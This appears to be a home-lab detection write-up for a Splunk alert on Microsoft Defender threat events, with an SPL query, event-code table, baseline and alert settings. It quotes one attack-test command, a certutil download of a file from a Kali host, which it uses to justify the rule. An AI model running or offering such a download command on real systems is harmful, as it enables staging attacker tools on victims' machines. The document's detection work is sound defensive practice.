# Detection: Defender detected a threat

**Why it exists:** coverage test T1105-7 (2026-12-17 20:48) - `certutil -urlcache -split -f
http://192.168.50.50:8000/tool.txt` (download from kali). Microsoft Defender BLOCKED it before it started
(`Trojan:Win32/Ceprolad.A`, Severe, action Remove) - but its record stayed on win-target: no alarm, no AI, no
IRIS case, no Discord card. **The SOC could not see that an attack had just been stopped.** A blocked attack
still means someone is trying.

**Fix part 1 - collect the log:** `configs/splunk-uf/inputs.conf` now sends
`Microsoft-Windows-Windows Defender/Operational` to `index=wineventlog` (backup of the old file on win-target:
`inputs.conf.bak-2026-12-17`). The forwarder reads the channel from the beginning, so older events arrived too.

**MITRE ATT&CK:** not one technique - it is a sensor. The threat name tells the technique (Ceprolad = certutil
abuse = T1105 / T1140). The AI is told to name the technique only if the facts show it.

**Data:** Defender Operational log, `index=wineventlog source="*Windows Defender*"`:
| Event | Meaning | Fields here |
| --- | --- | --- |
| 1116 | threat detected | `Threat_Name`, `Severity_Name`, `Path` (file or `CmdLine:_...` = the command line), `Process_Name`, `Detection_User` (SYSTEM = Defender itself) |
| 1117 | action taken | + `Action_Name` (Remove, Quarantine, Block...) |
| 1118 / 1119 | action FAILED (non-critical / critical) | the threat may still be there |

**Baseline (2026-12-17, everything the channel held):** exactly one 1116 + one 1117 - tonight's test. Normal
events seen: 1000/1001/1013 scans, 1150-1152 health heartbeats, 2000-2014 definition updates, **5007 x47
settings changes** (to sort out before coverage test T1562.001 - attackers turning Defender off also cause 5007).

```spl
index=wineventlog source="*Windows Defender*" EventCode IN (1116,1117,1118,1119)
| eval step=case(EventCode=1116,"detected", EventCode=1117,"action taken: ".Action_Name, EventCode=1118,"action FAILED (non-critical)", EventCode=1119,"action FAILED (CRITICAL)")
| stats min(_time) as _time, max(_time) as last_seen, count, values(Threat_Name) as threats, values(Severity_Name) as severity, values(step) as what_defender_did, values(Path) as where, values(Process_Name) as process by host
| eval last_seen=strftime(last_seen,"%Y-%m-%d %H:%M:%S")
```

## Alert settings (CLONE the T1047 alarm, so the webhook secret is never typed)
| Setting | Value |
| --- | --- |
| Name | `Defender detected a threat` (must match the triage app's ALERT_RULES exactly) |
| Description | `Microsoft Defender detected, blocked or failed to block a threat` |
| Schedule | cron `*/10 * * * *`, time range **Last 10 minutes** |
| Trigger | for each result |
| Throttle | field `host`, 1 hour |
| Actions | Add to Triggered Alerts (severity High) + the Webhook (kept from the clone) |

## Known weaknesses
- Only what Defender recognises. Unknown or modified tools are not detected - the Sysmon alarms remain needed.
- If an attacker turns Defender off first, no more 1116 - that is the job of a separate "Defender turned off"
  alarm (5001 / 5007), planned with coverage test T1562.001.
- Only win-target sends this log.
